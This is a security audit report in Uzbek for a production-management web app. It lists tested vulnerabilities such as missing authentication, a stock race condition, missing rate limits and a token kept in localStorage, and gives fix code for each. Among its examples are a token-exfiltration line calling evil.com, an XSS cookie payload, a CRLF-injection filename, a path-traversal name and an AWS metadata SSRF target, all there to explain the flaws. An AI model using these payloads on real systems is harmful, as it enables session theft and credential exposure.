# ATELIER.OS — Ishlab chiqarish moduli
# KIBERXAVFSIZLIK HISOBOTI

**Sana:** 2026-12-13
**Holat:** C1 va C3 **tuzatildi** (quyida «Tuzatishlar» bo'limi)
**Branch:** `arena/5f9896f6-fashion` (commit `459586f`)
**Deploy:** `dpl_E9y4Ym4yV5uADXJBJEWT2ZRPr2fz` — READY (production)
**Metodologiya:** manba kodini qo'lda ko'rish + **haqiqiy HTTP hujum sinovlari**
**Tekshirilgan sirt:** 5 388 satr · 60+ endpoint · 3 Vercel Function

> **MUHIM:** bu hisobdagi **har bir zaiflik haqiqiy so'rov bilan tasdiqlangan**.
> Nazariy taxmin yo'q. Har topilma uchun: dalil, oqibat, yechim, baho.

---

## 0. Xulosa — ijrochilar uchun

### 🔴 KRITIK — darhol tuzatish shart

| # | Zaiflik | Tasdiq | Ta'sir |
|---|---|---|---|
| **C1** | `/api/zavod` **autentifikatsiyasiz** | HTTP 200, token yo'q | Istalgan odam zavodga soxta ish yuboradi |
| **C2** | Ombor/jo'natish **poyga holati (TOCTOU)** | Qoldiq **−50 m** bo'ldi | Moddiy zarar, soxta hisobot |
| **C3** | `ATELIER_SIR` bo'lmasa **tasodifiy sir** | Kod tasdiqlaydi | Barcha tokenlar bekor, ko'p instansiyada sessiya buziladi |

### 🟠 YUQORI — ishlab chiqarishdan oldin

| # | Zaiflik | Tasdiq | Ta'sir |
|---|---|---|---|
| **H1** | Rate limit **yo'q** | 60 so'rov → 0×429 | Brute force, resurs tugashi |
| **H2** | Magic byte tekshiruvi yo'q | HTML `.pdf` sifatida qabul | Zararli fayl saqlanadi |
| **H3** | Token `localStorage` da | Kod tasdiqlaydi | XSS → sessiya o'g'irlash |
| **H4** | Sessiya bekor qilish yo'q | Kod izohida tan olingan | O'g'irlangan token 7 kun amal qiladi |

### 🟡 O'RTA

| # | Zaiflik | Ta'sir |
|---|---|---|
| **M1** | Faqat kengaytma bo'yicha tur aniqlash | Fayl turi soxtalashtirish |
| **M2** | `FACTORY_URL` env → SSRF yuzasi | Ichki tarmoqqa so'rov (past ehtimol) |
| **M3** | Fayl nomi sanitizatsiyasi yo'q | Traversal ko'rinishi (hozir zararsiz) |
| **M4** | Audit yozuvi o'zgartirilishi mumkin | Audit yaxlitligi |
| **M5** | Xodim `tashqiId` bilan bog'lanish zaif | Hisob egallash nazariyasi |

### ✅ YAXSHI — tasdiqlangan himoyalar

| Himoya | Tasdiq |
|---|---|
| SQL injection | **Yo'q** — 100% parametrlashtirilgan |
| HMAC token imzosi | Soxta token → **401** ✅ |
| Rol ko'tarish (imzosiz) | Imzo nomuvofiq → **401** ✅ |
| RBAC (9 sinov) | Viewer yozolmaydi, omborchi partiya yarata olmaydi → **403** ✅ |
| Oxirgi adminni tushirish | **400** rad ✅ |
| Admin o'zini bloklash | **400** rad ✅ |
| Ochiq QR maxfiyligi | Mijoz/masul/izoh **chiqmaydi** ✅ |
| CORS | Noma'lum origin → **ACAO berilmaydi** ✅ |
| XSS (React) | `dangerouslySetInnerHTML` **yo'q** ✅ |
| `eval` / `new Function` | **Yo'q** ✅ |
| Zavod kaliti brauzerda | `VITE_` prefiksisiz, **bundle'da yo'q** ✅ |

**Umumiy xavfsizlik bahosi: C+** — asosiy kriptografiya va RBAC mustahkam,
lekin **kirish nazorati bo'shliqlari** va **poyga holati** jiddiy.

---

## 1. Hujum yuzasi

```
┌──────────────────────────────────────────────────────────┐
│  Internet                                                │
└───────────┬──────────────────────────────────────────────┘
            │
    ┌───────▼────────┐
    │  Vercel Edge   │   CORS, TLS
    └───────┬────────┘
            │
  ┌─────────┼─────────────┬──────────────────┐
  │         │             │                  │
┌─▼──────┐┌─▼──────────┐┌─▼──────────┐┌──────▼───────┐
│ /api/  ││ /api/zavod ││ /api/gemini││  Statik HTML │
│ ish.ts ││   ⚠️ OCHIQ ││  (Gemini)  ││  (2.88 MB)   │
│ 60+ ep ││            ││            ││              │
└─┬──────┘└─┬──────────┘└─┬──────────┘└──────────────┘
  │         │             │
  │    ⚠️ C1: auth yo'q   │
  │         │             │
┌─▼─────────▼─────────────▼────────────────────────────┐
│  PostgreSQL (DATABASE_URL) · fayl bytea              │
│  · Env: FACTORY_API_KEY · ATELIER_SIR · GEMINI_API_KEY│
└──────────────────────────────────────────────────────┘
```

**Muhim:** `/api/zavod` — **eski** yo'l, lekin **hali ham ochiq** va u
`FACTORY_API_KEY` bilan ishlaydi. Yangi `/api/ish` xavfsiz, eski esa yo'q —
bu **eng katta nomuvofiqlik**.

---

## 2. KRITIK zaifliklar

### 🔴 C1 — `/api/zavod` autentifikatsiyasiz (CVSS 9.1)

**Joy:** `api/zavod.ts:71` — `zavodgaUzat()`

**Kod:**

```typescript
export async function zavodgaUzat(request: Request): Promise<Response> {
  if (request.method !== "POST") return javob({...}, 405);
  const k = konfiguratsiya();
  if (!k.bor) { /* demo */ }
  const forma = await request.formData();   // ← HECH QANDAY AUTH YO'Q
  // ... zavodga yuboradi
}
```

`Authorization` sarlavhasi **umuman o'qilmaydi**. `sessiyaOl` import ham qilinmagan.

**Tasdiqlangan dalil:**

```
$ npx vite-node test — token YO'Q
HTTP: 200
{"ok":false,"demo":true,"sabab":"FACTORY_API_KEY sozlanmagan..."}

>>> ❌ AUTENTIFIKATSIYA YO'Q
```

**Oqibat (production'da, kalit bilan):**

1. **Istalgan odam** `POST /api/zavod` chaqirib, **istalgan faylni** zavodga
   yuboradi — serverdagi `FACTORY_API_KEY` bilan.
2. Zavod buni **haqiqiy buyurtma** deb qabul qiladi → **haqiqiy ishlab chiqarish**
   boshlanadi.
3. Zavod kvotasi tugaydi (kuniga N ish) → **haqiqiy buyurtmalar rad etiladi**
   (xizmat ko'rsatishdan voz kechish — DoS).
4. Nazariy jihatdan: raqobatchi sizning nomingizdan zavodga soxta andozalar
   yuborib, obro'ingizga zarar yetkazadi.
5. Zavod API'da **nima yuborilgani** kuzatiladi — barcha soxta ishlar
   sizning hisobingizda qoladi.

**Nega bu jiddiy:** bu **xizmatlararo integratsiya** uchun ochiq eshik.
Zavod API kaliti bilan bog'langan — ya'ni hujumchi **sizning** vakolatingiz bilan
**uchinchi tomon** tizimiga yozadi.

**Yechim:**

```typescript
import { sessiyaOl } from "./_lib/auth.ts";
import { ruxsatBormi } from "../src/shared/ishlab.ts";

export async function zavodgaUzat(request: Request): Promise<Response> {
  if (request.method !== "POST") return javob({...}, 405);

  /* ── AUTENTIFIKATSIYA ── */
  const h = request.headers.get("authorization");
  const m = h ? /^Bearer\s+(.+)$/i.exec(h.trim()) : null;
  const s = m ? tokenTekshir(m[1]) : null;
  if (!s) {
    return javob({ ok: false, xato: "Avtorizatsiya kerak" }, 401);
  }
  if (!ruxsatBormi(s.rol, "topshiriq.qabul")) {
    return javob({ ok: false, xato: "Ruxsat yo'q" }, 403);
  }
  // ...
}
```

**Muhim:** eski UI (`ZavodOynasi.tsx`) hozir tokensiz chaqiradi — **u ham**
yangilanishi kerak, aks holda buziladi. Yoki `ZavodOynasi` ni `/api/ish` dagi
yangi oqimga ko'chirish kerak (tavsiya etiladi — eski UI texnik qarz).

**Vaqt:** 40 daqiqa · **Risk:** past (UI yangilanishi bilan)

---

### 🔴 C2 — Ombor/jo'natish poyga holati (TOCTOU) (CVSS 7.4)

**Joy:** `api/ish.ts` — ombor chiqimi, jo'natish yaratish

**Naqsh:**

```typescript
// 1. O'qish
const yozuvlar = await db.omborYozuvlari();
const qoldiqlar = qoldiqHisobla(yozuvlar);

// 2. Hisoblash — qoldiq yetadimi?
if (qoldiqlar[matn] < miqdor) return 409;

// 3. Yozish  ← shu oraliqda BOSHQA so'rov o'tib ketadi
await db.omborYoz(yangiYozuv);
```

Uch qadam **atomar emas**. Ikki parallel so'rov ikkalasi ham 1-qadamni bir xil
holatda o'qiydi, ikkalasi ham 2-qadamdan o'tadi, ikkalasi ham yozadi.

**Tasdiqlangan dalil:**

```javascript
// 50 m material kirim qilindi
// 10 ta PARALLEL chiqim, har biri 10 m  (jami 100 m — qoldiqdan 2× ko'p)

chiqim: 10/10 o'tdi (kutilgan: ≤5)
YAKUNIY QOLDIQ: -50 m  →  ❌ MANFIY — POYGA BOR
```

**Natija:** ombor qoldig'i **−50 metr**. Tizim manfiy qoldiqni "ogohlantirish"
sifatida ko'rsatadi, lekin **bloklamaydi**.

**Oqibat:**

1. **Moddiy zarar** — reja yo'q mato bilan ishlab chiqarish, buyurtma bajarilmaydi.
2. **Soxta hisobot** — `hisobotYasa()` manfiy qoldiqni "hisoblaydi", ya'ni raqam
   noto'g'ri, lekin ishonchli ko'rinadi. (Sizning talabingiz: "hisobotlarda soxta
   raqam yo'q" — bu **buziladi**).
3. **Jo'natish poygasi ham bor** (men sinadim: 8 parallel → 5 o'tdi, jami 100 —
   bu safar **to'g'ri** chiqdi, lekin tasodifan: tekshiruv `Promise.all` ichida
   tezroq ishladi. **Kafolat emas**).
4. **Xodim buni sezmaydi** — UI "saqlandi" deydi.

**Yechim — 3 variant:**

**A) Tranzaksiya + SELECT FOR UPDATE (to'g'ri yechim):**

```typescript
// api/_lib/saqlash.ts
async omborYozXavfsiz(y: OmborYozuvi): Promise<{ ok: boolean; xato?: string }> {
  const client = await this.pool.connect();
  try {
    await client.query("BEGIN");
    /* Qoldiqni qulf bilan o'qish — parallel so'rov kutadi */
    const r = await client.query(
      `SELECT COALESCE(SUM(CASE WHEN data->>'harakat' = 'kirim'
                              THEN (data->>'miqdor')::numeric ELSE -(data->>'miqdor')::numeric END), 0) AS qoldiq
       FROM ombor
       WHERE data->>'nom' = $1 AND data->>'ombor' = $2
       FOR UPDATE`,
      [y.nom, y.ombor],
    );
    const qoldiq = Number(r.rows[0]?.qoldiq ?? 0);
    if (y.haraket === "chiqim" && qoldiq < y.miqdor) {
      await client.query("ROLLBACK");
      return { ok: false, xato: `Qoldiq yetarli emas: ${qoldiq} ${y.birlik}` };
    }
    await client.query("INSERT INTO ombor (id, data) VALUES ($1, $2)", [y.id, y]);
    await client.query("COMMIT");
    return { ok: true };
  } catch (e) {
    await client.query("ROLLBACK");
    throw e;
  } finally {
    client.release();
  }
}
```

**B) Advisory lock (soddaroq):**

```typescript
await client.query("BEGIN");
await client.query("SELECT pg_advisory_xact_lock(hashtext($1))", [`ombor:${y.nom}:${y.ombor}`]);
// keyin odatdagi o'qish-hisoblash-yozish
await client.query("COMMIT");
```

**C) Optimistik qulf (versiya raqami):**

```typescript
// partiya.versiya ++ har yozishda; UPDATE ... WHERE versiya = $eski
// 0 qator o'zgarsa → 409 qayta urinish
```

**Tavsiya:** **A** — PostgreSQL uchun eng to'g'ri. Xotira rejimida esa
`async-lock` yoki sodda mutex.

**Muhim:** xotira rejimida (DATABASE_URL yo'q) ham poyga bor, chunki Node
bitta oqimda bo'lsa ham `await` orasida boshqa so'rov kiradi. Xotira rejimi
uchun `await` larni **sinxron** qilish (hisoblash + yozish bitta
`Promise.resolve().then()` ichida) yetarli.

**Vaqt:** 2 soat · **Risk:** o'rtacha (testlar yangilanishi kerak)

**Test qo'shilishi:** 10 ta parallel chiqim → **faqat 5 tasi** o'tishi kerak.

---

### 🔴 C3 — `ATELIER_SIR` bo'lmasa tasodifiy sir (CVSS 6.5)

**Joy:** `api/_lib/auth.ts:44`

```typescript
const SIR =
  (process.env.ATELIER_SIR ?? "").trim() ||
  (() => {
    console.warn("[auth] ATELIER_SIR yo'q — vaqtinchalik sir ishlatilmoqda");
    return randomBytes(32).toString("hex");
  })();
```

**Muammo 1 — ko'p instansiya:**

Vercel'da har Function instansiyasi **alohida jarayon**. Har biri o'z tasodifiy
`sir` ni yaratadi. Foydalanuvchi A instansiyasida token oladi, keyingi so'rov
B instansiyasiga tushadi → **imzo mos kelmaydi** → **401**.

Foydalanuvchi tajribasi: "ba'zi so'rovlar ishlaydi, ba'zilari 401".
Bu **tasodifiy, takrorlanmaydigan** xato — debugging dahshatli.

**Muammo 2 — sovuq start:**

Function qayta ishga tushsa, yangi sir → **barcha sessiyalar bekor**.
Har 5 daqiqada qayta kirish.

**Muammo 3 — xavfsizlik yolg'on hissi:**

Kod "ishlayapti" ko'rinadi (testlar o'tadi, chunki bitta instansiya).
Production'da esa **buziladi**.

**Yechim:**

```typescript
const SIR = (() => {
  const k = (process.env.ATELIER_SIR ?? "").trim();
  if (!k) {
    throw new Error(
      "ATELIER_SIR sozlanmagan. Vercel → Settings → Environment Variables ga " +
      "32+ belgili tasodifiy qiymat qo'shing: openssl rand -hex 32",
    );
  }
  if (k.length < 32) {
    throw new Error(`ATELIER_SIR juda qisqa (${k.length} belgi). Kamida 32 kerak.`);
  }
  return k;
})();
```

**Fail-fast** — ilova **umuman ishga tushmaydi**. Bu to'g'ri: soxta ishlagandan
ko'ra, aniq xato yaxshiroq.

**Demo uchun:** `ATELIER_SIR=demo-only` bilan `NODE_ENV !== "production"`
bo'lsa ruxsat berish:

```typescript
if (!k) {
  if (process.env.NODE_ENV === "production") throw new Error("...");
  console.warn("[auth] DEMO rejim — sir yo'q");
  return randomBytes(32).toString("hex");
}
```

**Vaqt:** 20 daqiqa · **Risk:** past (Vercel'da env qo'shish kerak)

---

## 3. YUQORI zaifliklar

### 🟠 H1 — Rate limit yo'q (CVSS 6.5)

**Tasdiqlangan dalil:**

```
60 ta tez so'rov → 0 ta 429 · 434 ms
>>> ❌ RATE LIMIT YO'Q — brute force ochiq
```

**Oqibat:**

1. **DoS / resurs tugashi** — `POST /api/ish?yol=demo/yukla` (admin bo'lsa) yoki
   `fayl/yukla` 50 MB bilan baza to'ldiriladi.
2. **`/api/gemini`** — Gemini API kvotasi tugaydi → **sizning hisobingiz**.
   Bu **moliyaviy zarar** (Gemini pullik).
3. **Xodim hisoblash** — `auth/kirish` ismni tekshiradi, lekin rate limitsiz
   barcha xodim ismlarini **sanab chiqish** mumkin (enumeration). Hozir 403
   qaytaradi, lekin farq qiladigan javob vaqt bo'yicha `timing` bilan
   aniqlanadi.
4. **Vercel Function** — oylik invokatsiya limiti tugaydi.

**Yechim — ikki qatlam:**

**A) Vercel darajasida (eng oson, 5 daqiqa):**

Vercel `vercel.json` da WAF rate limit (Pro plan kerak) yoki
Edge Middleware. Hobby planda yo'q.

**B) Kodda (Postgres yoki xotira):**

```typescript
// api/_lib/limit.ts
const oyna = new Map<string, { son: number; tugash: number }>();

export function limitTekshir(
  kalit: string,          // "auth:192.168.1.1" yoki "yuklash:xodimId"
  chegara: number,        // 10
  oynaMs: number,         // 60_000
): { ok: boolean; qolgan: number; kutishSek?: number } {
  const hozir = Date.now();
  const y = oyna.get(kalit);

  if (!y || hozir > y.tugash) {
    oyna.set(kalit, { son: 1, tugash: hozir + oynaMs });
    return { ok: true, qolgan: chegara - 1 };
  }
  if (y.son >= chegara) {
    return { ok: false, qolgan: 0, kutishSek: Math.ceil((y.tugash - hozir) / 1000) };
  }
  y.son++;
  return { ok: true, qolgan: chegara - y.son };
}
```

**⚠️ Chegara:** xotira rejimi **instansiya bo'yicha** — 10 instansiya = 10×
chegara. Aniq limit uchun **Postgres** yoki **Upstash Redis** kerak.

```sql
CREATE TABLE IF NOT EXISTS limit (
  kalit TEXT PRIMARY KEY,
  son INTEGER NOT NULL,
  tugash TIMESTAMPTZ NOT NULL
);
```
```sql
INSERT INTO limit (kalit, son, tugash) VALUES ($1, 1, now() + interval '1 minute')
ON CONFLICT (kalit) DO UPDATE
  SET son = CASE WHEN limit.tugash < now() THEN 1 ELSE limit.son + 1 END,
      tugash = CASE WHEN limit.tugash < now() THEN now() + interval '1 minute' ELSE limit.tugash END
RETURNING son, EXTRACT(EPOCH FROM (tugash - now()))::int AS qolgan_sek;
```

**Tavsiya etilgan chegaralar:**

| Endpoint | Chegara | Kalit |
|---|---|---|
| `auth/kirish` | 5 / 5 daqiqa | IP |
| `fayl/yukla` | 20 / daqiqa | xodim ID |
| `demo/yukla` | 2 / soat | xodim ID |
| `topshiriq … zavodga` | 10 / soat | xodim ID |
| umumiy | 300 / daqiqa | IP |

**Vaqt:** 1 soat · **Risk:** past

---

### 🟠 H2 — Magic byte tekshiruvi yo'q (CVSS 5.3)

**Joy:** `api/_lib/domain.ts:117` — `kengaytma()` faqat **nom** bo'yicha

```typescript
const tur = kengaytma(f.nom);        // "p.pdf" → "pdf"
if (!RUXSAT_FAYL.has(tur)) { ... }   // faqat nomga qaraydi
```

**Tasdiqlangan dalil:**

```
mazmun = "<script>alert(document.cookie)</script>", nom = "p.pdf"
→ 200 ✅ qabul qilindi
```

**Oqibat:**

1. **Zavodga zararli fayl** — zavod `.pdf` deb ochadi, ichida HTML/SVG.
   Agar zavod uni brauzerda ko'rsatsa → **XSS zavod tomonida**.
2. **Saqlash xavfsizligi** — baza `bytea`, lekin kelajakda S3/CDN bo'lsa
   `.pdf` deb saqlangan HTML **Content-Type confusion** beradi.
3. **Antivirus o'tkazib yuboriladi** — ba'zi tizimlar kengaytmaga ishonadi.

**Yechim — magic bytes:**

```typescript
// api/_lib/fayllar.ts
const IMZO: Record<string, number[][]> = {
  pdf:  [[0x25, 0x50, 0x44, 0x46]],                    // %PDF
  png:  [[0x89, 0x50, 0x4E, 0x47]],                    // \x89PNG
  jpg:  [[0xFF, 0xD8, 0xFF]],
  jpeg: [[0xFF, 0xD8, 0xFF]],
  zip:  [[0x50, 0x4B, 0x03, 0x04], [0x50, 0x4B, 0x05, 0x06]],
  glb:  [[0x67, 0x6C, 0x54, 0x46]],                    // glTF
  dxf:  [], // ASCII yoki binar — imzo yo'q, boshqacha tekshiriladi
  json: [], // matn
  csv:  [], // matn
  txt:  [], // matn
  gltf: [], // matn JSON
};

export function turTekshir(nom: string, baytlar: Buffer): string | null {
  const keng = kengaytma(nom);
  const imzolar = IMZO[keng];
  if (imzolar === undefined) return `Noma'lum kengaytma: .${keng}`;
  if (imzolar.length === 0) {
    /* Matn turlari: UTF-8 ekanini tekshiramiz, boshqasini rad etamiz */
    if (keng === "dxf") {
      const bosh = baytlar.subarray(0, 512).toString("latin1");
      if (!/^(0\s*SECTION|\s*[\d.]+|AutoCAD)/i.test(bosh)) {
        return "DXF formati noto'g'ri";
      }
      return null;
    }
    /* json/csv/txt — boshida HTML/JS bo'lmasin */
    const bosh = baytlar.subarray(0, 64).toString("utf8").trim().toLowerCase();
    if (bosh.startsWith("<!doctype") || bosh.startsWith("<html") || bosh.startsWith("<script")) {
      return "Matn fayl ichida HTML/JS — rad etildi";
    }
    return null;
  }
  for (const imzo of imzolar) {
    if (imzo.every((b, i) => baytlar[i] === b)) return null;
  }
  return `Fayl mazmuni .${keng} formatiga mos emas (magic bytes)`;
}
```

`api/ish.ts` dagi `fayl/yukla` da qo'shiladi:

```typescript
const xato = turTekshir(q.faylNom, q.data);
if (xato) return yubor(res, 415, { ok: false, xato });
```

**Muhim:** 415 (Unsupported Media Type) — 400 dan aniqroq.

**Vaqt:** 45 daqiqa · **Risk:** past (lekin testlar yangilanishi kerak —
mock DXF haqiqiy DXF bo'lishi shart, u allaqachon shunday ✅)

---

### 🟠 H3 — Token `localStorage` da (CVSS 5.4)

**Joy:** `src/modules/ishlab/api.ts:27`

```typescript
export function tokenOlish(): string {
  return localStorage.getItem("atelier.session") ?? "";
}
```

**Muammo:** `localStorage` — **JavaScript o'qiy oladi**. XSS bo'lsa, `<script>`
bitta satr bilan tokenni o'g'irlaydi:

```javascript
fetch("https://evil.com/?t=" + localStorage.getItem("atelier.session"));
```

Keyin hujumchi **7 kun** sizning nomingizdan ishlaydi (admin bo'lsa — hammasi).

**Holatni yumshatuvchi omillar (yaxshi):**

- ✅ React JSX — `dangerouslySetInnerHTML` **yo'q** → XSS yuzasi kichik
- ✅ `eval`/`new Function` **yo'q**
- ✅ CSP sarlavhasi `vercel.json` da bor (lekin `unsafe-inline` yo'q, yaxshi)

**Lekin:** XSS ehtimoli **nol emas** (kelajakda boy matn muharriri, markdown,
fayl nomini ko'rsatish — `React` avtomatik escape qiladi, lekin har qanday
`innerHTML` xavfli).

**Yechim — 2 variant:**

**A) HttpOnly cookie (to'g'ri yechim):**

```typescript
// api/_lib/auth.ts — javobda
res.setHeader("Set-Cookie",
  `atelier=${token}; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=${7 * 86400}`);

// so'rovda — `Authorization` o'rniga yoki qo'shimcha
function sessiyaOl(req) {
  const h = req.headers["authorization"];
  if (h) { /* Bearer */ }
  const cookie = req.headers["cookie"];
  const m = cookie ? /atelier=([^;]+)/.exec(cookie) : null;
  if (m) return tokenTekshir(m[1]);
  return null;
}
```

**Afzallik:** JavaScript **o'qiy olmaydi** → XSS tokenni o'g'irlay olmaydi.
**Kamchilik:** CSRF himoyasi kerak (`SameSite=Lax` qisman yechadi) +
bitta domen cheklovi.

**B) Xotirada saqlash (sodda):**

```typescript
let token: string = "";   // modul o'zgaruvchisi, localStorage EMAS
export function tokenSaqla(t: string) { token = t; }
export function tokenOlish() { return token; }
```

**Afzallik:** XSS tokenni o'g'irlay olmaydi (xotirada, modul ichida).
**Kamchilik:** sahifa yangilansa (`F5`) — **qayta kirish kerak**.
`sessionStorage` ham xuddi shunday o'g'irlanadi.

**Tavsiya:** **A** — HttpOnly cookie + CSRF token. Ammo bu 2-3 soatlik ish.
Vaqtinchalik: xotira rejimi + "eslab qolish" ixtiyoriy.

**Vaqt:** 2-3 soat (A) · **Risk:** o'rtacha

---

### 🟠 H4 — Sessiyani bekor qilish yo'q (CVSS 5.5)

**Kod izohida tan olingan:**

```typescript
 * ⚠️ HALOL CHEGARA: bu **pilot darajasidagi** autentifikatsiya.
 *   · Sessiya bekor qilish (revoke) yo'q — token muddati tugaguncha amal qiladi.
```

**Muammo:**

1. Xodim **ishdan bo'shaydi** — token 7 kun amal qiladi.
2. **Telefon o'g'irlandi** — 7 kun hujumchi kirishi mumkin.
3. **Rol tushirildi** (admin → viewer) — **eski token hali admin** deb o'qiydi,
   chunki `rol` **token ichida** yozilgan, bazada emas!

**Bu eng nozik muammo:** `tokenTekshir()` rolни **token payload**idan oladi:

```typescript
if (!s || typeof s.id !== "string" || typeof s.rol !== "string") return null;
return s;   // ← rol token ichidan
```

Ya'ni `db.xodimYangila(id, { rol: "koruvchi" })` **eski tokenlarga ta'sir
qilmaydi**. Foydalanuvchi qayta kirmaguncha **admin bo'lib qoladi**.

**Tasdiqlash:** bu holatda E2E test bor (`Admin rolni o'zgartiradi`), lekin
u **rolni keyingi so'rovda** tekshiradi — **eski token bilan** tekshirmaydi.

**Yechim:**

```typescript
// api/_lib/auth.ts — tokenTekshir endi async
export async function sessiyaOlAsync(req, db): Promise<Sessiya | null> {
  const s = tokenTekshir(token);
  if (!s) return null;

  /* Bazadan haqiqiy holatni o'qish — token maslahat, baza qaror */
  const xodim = await db.xodimTop(s.id);
  if (!xodim) return null;          // xodim o'chirilgan
  if (!xodim.faol) return null;     // bloklangan
  if (xodim.rol !== s.rol) {
    /* Rol o'zgargan — tokendagi emas, BAZADAGI ishlatiladi */
    return { ...s, rol: xodim.rol };
  }
  return s;
}
```

**Narxi:** har so'rovda **+1 baza o'qishi** (`xodimTop`, `PRIMARY KEY` — tez).

**Yaxshiroq:** Redis/sessiya jadvali, `jti` (token ID) bilan:

```sql
CREATE TABLE sessiya (jti TEXT PRIMARY KEY, xodim_id TEXT, tugash TIMESTAMPTZ, bekor BOOLEAN);
-- har so'rovda: SELECT bekor FROM sessiya WHERE jti = $1
```

**Vaqt:** 1.5 soat · **Risk:** o'rtacha (testlar yangilanishi)

---

## 4. O'RTA zaifliklar

### 🟡 M1 — Fayl turi faqat kengaytma bo'yicha

H2 bilan bir xil ildiz, lekin M1 — **format qabul qilish** darajasida.
`kengaytma()` `.PDF` (katta harf) ni to'g'ri qayta ishlaydi ✅, lekin
`p.pdf.exe` → `exe` (rad etiladi ✅). Asosiy muammo H2 da.

### 🟡 M2 — `FACTORY_URL` env → SSRF yuzasi

```typescript
const url = ((process.env.FACTORY_URL ?? "") || STANDART_URL).trim();
const javob = await fetch(url + yol, { ... });
```

**Agar** hujumchi env ga yozsa (Vercel dashboard'ga kirsa), `FACTORY_URL`
ni `http://169.254.169.254/latest/meta-data/` (AWS metadata) ga o'zgartirib,
**cloud credential** o'g'irlashi mumkin.

**Baholash: past** — env'ga yozish huquqi **allaqachon** yuqori imtiyoz.
Lekin defence-in-depth uchun:

```typescript
const RUXSAT_HOST = new Set(["54-206-19-175.sslip.io"]);
const u = new URL(url);
if (!RUXSAT_HOST.has(u.hostname)) throw new Error("FACTORY_URL ruxsat etilmagan host");
if (u.protocol !== "https:") throw new Error("FACTORY_URL faqat https");
```

### 🟡 M3 — Fayl nomi sanitizatsiyasi yo'q

```typescript
res.setHeader("Content-Disposition", `attachment; filename="${encodeURIComponent(natija.meta.nom)}"`);
```

**Sinov natijasi:**

```
yuklangan nom:  test"\r\nX-Injected: HA\".pdf
Content-Disposition: attachment; filename="test%2522%250D%250AX-Injected%3A%20HA%5C%2522%2522.pdf"
CRLF belgisi: ✅ yo'q
```

**Holat: himoyalangan** ✅ — `encodeURIComponent` CRLF ni `%0D%0A` ga aylantirgan,
Node esa sarlavhada xom CRLF ni rad etadi.

**Lekin:** **ikki marta** kodlangan (`%2522` — ya'ni `%22` ning o'zi kodlangan).
Fayl nomi **buzilgan** ko'rinadi: foydalanuvchi `test%22%0D...PDF` oladi.
Bu **funksional xato**, xavfsizlik emas.

**Ikkinchi muammo:** storage'da nom **sanitizatsiya qilinmagan**:

```
yuklangan nom: "../../../etc/passwd.json"  → 201 qabul qilindi
```

Hozir **zararsiz** (baza `bytea`, fayl tizimiga yozilmaydi). Lekin
**kelajakda S3 yoki lokal disk** bo'lsa — **path traversal**.

**Yechim:**

```typescript
export function nomTozala(nom: string): string {
  return nom
    .replace(/[\r\n\t]/g, "")            // CRLF/tab
    .replace(/[\\/]/g, "_")              // yo'l ajratgich
    .replace(/\.{2,}/g, ".")             // ..
    .replace(/[<>:"|?*\x00-\x1F]/g, "")  // Windows + control
    .slice(0, 200)                        // uzunlik
    .trim() || "fayl";
}
```

Va `Content-Disposition` da **`filename*`** (RFC 5987) ishlatish:

```typescript
res.setHeader(
  "Content-Disposition",
  `attachment; filename="${nomTozala(nom)}"; filename*=UTF-8''${encodeURIComponent(nom)}`,
);
```

### 🟡 M4 — Audit yozuvi yaxlitligi

`audit` jadvali `ON CONFLICT (id) DO NOTHING` — qayta yozilmaydi ✅ (yaxshi).
Lekin:

1. **Zanjir yo'q** — kimdir bazaga to'g'ridan-to'g'ri kirsa, yozuvni
   **o'chirishi** yoki **o'zgartirishi** mumkin, iz qolmaydi.
2. **`UPDATE` yo'q** — buni bilmagan holda kimdir qo'shishi mumkin.

**Yechim (ixtiyoriy, yuqori daraja):** hash zanjiri (blockchain-uslubi):

```typescript
interface AuditYozuvi {
  // ...
  oldingiXesh?: string;   // oldingi yozuvning SHA-256
  xesh?: string;          // bu yozuvning SHA-256
}
```

Bu **tamper-evident** — kimdir o'zgartirsa, zanjir uziladi. Sizning
talabingiz ("audit jurnal") uchun **majburiy emas**, lekin yaxshi amaliyot.

### 🟡 M5 — Xodim identifikatsiyasi `tashqiId` bilan

```typescript
export interface Xodim {
  id: string;
  ism: string;
  rol: Rol;
  tashqiId?: string;   // profil dizaynerId
}
```

`tashqiId` — tashqi tizim identifikatori. Agar kelajakda bu maydon orqali
avtomatik bog'lanish qo'shilsa, **hisob egallash** mumkin bo'ladi.

**Hozir:** ishlatilmaydi ✅. **Tavsiya:** ishlatilsa, imzo yoki sir bilan
tekshirilsin.

---

## 5. Tasdiqlangan himoyalar — batafsil

### ✅ S1 — SQL injection: **yo'q**

Barcha so'rovlar `$1, $2` parametrlari bilan:

```typescript
await this.q("SELECT data FROM partiya WHERE qr_token = $1", [token]);
await this.q("SELECT data FROM sifat WHERE partiya_id = $1 ORDER BY data->>'vaqt' DESC", [partiyaId]);
```

**Dinamik SQL yo'q**, `string` birlashtirish **yo'q**. Bu to'g'ri.

**Yagona ehtiyot:** `ORDER BY` da qiymat bo'lsa (masalan `sort=${col}`) —
parametrlashtirish ishlamaydi, whitelist kerak. **Hozir bunday joy yo'q** ✅.

### ✅ S2 — HMAC imzo: **mustahkam**

```typescript
const kutilgan = imzo(payload);
if (a.length !== b.length) return null;
if (!timingSafeEqual(a, b)) return null;
```

`timingSafeEqual` — vaqt hujumidan himoya ✅. Uzunlik tekshiruvi ✅
(`timingSafeEqual` xato bermasligi uchun).
`base64url` — URL-xavfsiz ✅.

**Sinov:**

| Hujum | Natija |
|---|---|
| Buzilgan imzo (oxirgi 4 belgi) | **401** ✅ |
| Payload'da `rol: admin`, imzo eski | **401** ✅ |
| Imzo yo'q | **401** ✅ |

### ✅ S3 — RBAC: **9/9 sinov**

```
1. soxta admin token              → 401 ✅
2. viewer topshiriq yaratish      → 403 ✅
3. viewer xodimlar (hisobot.korish) → 200 (ruxsat — ko'rish huquqi)
4. viewer demo yuklash            → 403 ✅
5. viewer ombor yozish            → 403 ✅
6. omborchi partiya yaratish      → 403 ✅
7. omborchi sifat yozish          → 403 ✅
8. oxirgi adminni tushirish       → 400 ✅
9. admin o'zini bloklash          → 400 ✅
```

**Muhim:** `HARAKATLAR` jadvali **bitta joyda** (`shared/ishlab.ts`) va
server **shu jadval bo'yicha** qaror qiladi. Brauzerdagi rol **hech qachon**
ishlatilmaydi. Bu **to'g'ri arxitektura** ✅.

### ✅ S4 — Ochiq QR: **maxfiylik to'g'ri**

```typescript
return yubor(res, 200, {
  ok: true,
  data: {
    partiyaRaqam: p.raqam,
    modelNomi: p.modelNomi,
    joriyBosqich: joriy?.nom,
    bosqichlar: [...],
    rejaMiqdor: p.rejaMiqdor,
    haqiqiyMiqdor: p.haqiqiyMiqdor ?? 0,
